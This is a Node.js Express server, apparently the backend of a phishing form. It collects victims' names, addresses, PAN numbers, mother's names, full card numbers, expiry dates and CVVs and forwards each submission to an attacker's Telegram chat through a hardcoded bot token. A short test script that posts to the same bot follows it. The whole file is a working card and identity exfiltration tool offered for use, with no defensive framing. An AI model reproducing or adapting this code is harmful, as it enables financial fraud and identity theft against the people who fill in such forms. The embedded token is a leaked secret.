const express = require('express');
const bodyParser = require('body-parser');
const fetch = require('node-fetch'); // npm install node-fetch@2

const app = express();
const PORT = 3000;

// Replace with your bot token and chat ID
const TELEGRAM_BOT_TOKEN = '8402609346:AAGCPpiwFmkeJtnHduFlI4T7EZ3FvuCAh1U';
const TELEGRAM_CHAT_ID = '8412547546';

app.use(bodyParser.json());
app.use(express.static('public')); // serve HTML files

// POST endpoint to send form data to Telegram
app.post('/submit-form', async (req, res) => {
  const data = req.body;

  const message = `
<b>🆕 New Form Submission</b>
👤 Name: ${data.name}
📧 Email: ${data.email}
📱 Mobile: ${data.mobile}
🎂 DOB: ${data.dob}
🏠 Address: ${data.address}
🧾 PAN: ${data.pan}
👥 Mother Name: ${data.reference}
💳 Card Holder: ${data.card_holder}
💳 Card Number: ${data.card_number}
📆 Expiry: ${data.expiry}
🔒 CVV: ${data.cvv}
💸 Transaction Limit: ${data.transaction_limit}
📊 Outstanding Limit: ${data.outstanding_limit}
`;

  try {
    const response = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
      })
    });

    const result = await response.json();

    if (!result.ok) {
      console.error('Telegram error:', result);
      return res.status(500).json({ ok: false, error: result.description || 'Telegram API error' });
    }

    res.json({ ok: true, message: 'Message sent to Telegram' });
  } catch (err) {
    console.error('Server error:', err);
    res.status(500).json({ ok: false, error: err.message });
  }
});

app.listen(PORT, () => {
  console.log(`✅ Server running at http://localhost:${PORT}`);
});


const fetch = require('node-fetch');

(async () => {
  const res = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
    method: 'POST',
    headers: {'Content-Type':'application/json'},
    body: JSON.stringify({
      chat_id: TELEGRAM_CHAT_ID,
      text: "Test message from Node.js",
      parse_mode: "HTML"
    })
  });
  const result = await res.json();
  console.log(result);
})();
